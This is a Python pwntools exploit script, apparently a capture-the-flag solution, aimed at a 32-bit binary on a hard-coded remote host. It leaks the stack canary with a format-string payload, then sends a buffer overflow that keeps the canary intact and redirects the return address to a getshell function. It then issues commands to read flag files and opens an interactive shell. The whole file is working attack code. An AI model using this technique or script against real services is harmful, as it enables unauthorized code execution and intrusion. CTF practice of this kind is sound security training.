#!/usr/bin/env python3
import os
import re
import sys

os.environ.setdefault("XDG_CACHE_HOME", os.path.join(os.getcwd(), ".cache"))
os.environ.setdefault("PWNLIB_NOTERM", "1")

from pwn import *  # noqa: E402,F401,F403


HOST = args.HOST or "39.96.201.215"
PORT = int(args.PORT or 10004)
BIN = args.BIN or os.path.join(os.path.dirname(__file__), "attachment-5")

context.binary = ELF(BIN, checksec=False)
context.arch = "i386"
context.log_level = args.LOG or "info"

GETSHELL = context.binary.sym["getshell"]
BUF_TO_CANARY = 0x64
AFTER_CANARY_TO_RET = 0x0C


def parse_canary(output: bytes) -> int:
    text = output.decode("latin-1", errors="ignore")
    log.info("leak output: %r", text)

    # Static stack layout:
    # printf(buf) is called after `sub esp, 0xc; push buf`.
    # printf's first variadic word is therefore at caller ebp-0x84.
    # The canary is stored at caller ebp-0xc.
    # (0x84 - 0x0c) / 4 + 1 = 31, so %31$p is the canary.
    m = re.search(r"CANARY=(0x[0-9a-fA-F]+|\(nil\))", text)
    if not m:
        raise ValueError("missing CANARY marker in leak output")
    value = m.group(1)
    if value == "(nil)":
        raise ValueError("canary leak returned nil")
    canary = int(value, 16)
    if canary & 0xFF:
        raise ValueError(f"unexpected canary low byte: {canary:#x}")
    return canary


def exploit():
    io = remote(HOST, PORT, timeout=5)

    banner = io.recvrepeat(0.5)
    if banner:
        log.info("banner: %r", banner)

    # Keep the first read below 0x64 bytes so the real canary is not corrupted
    # before printf leaks it.
    leak_payload = b"CANARY=%31$p|EBP=%34$p|RET=%35$p\x00"
    io.send(leak_payload)
    leak = io.recvrepeat(0.5)
    canary = parse_canary(leak)
    log.success("canary = %#x", canary)
    log.success("getshell = %#x", GETSHELL)

    payload = flat(
        b"A" * BUF_TO_CANARY,
        p32(canary),
        b"B" * AFTER_CANARY_TO_RET,
        p32(GETSHELL),
    )
    io.send(payload)

    sleep(0.2)
    io.sendline(b"cat flag; cat /flag; cat /flag*; cat ./flag*")
    data = io.recvrepeat(2)
    print(data.decode("latin-1", errors="ignore"))
    io.interactive()


if __name__ == "__main__":
    tries = int(args.TRIES or 1)
    delay = float(args.DELAY or 3)
    last_error = None
    for i in range(tries):
        try:
            exploit()
            break
        except Exception as exc:
            last_error = exc
            log.warning("attempt %d/%d failed: %s", i + 1, tries, exc)
            if i + 1 < tries:
                sleep(delay)
    else:
        raise last_error
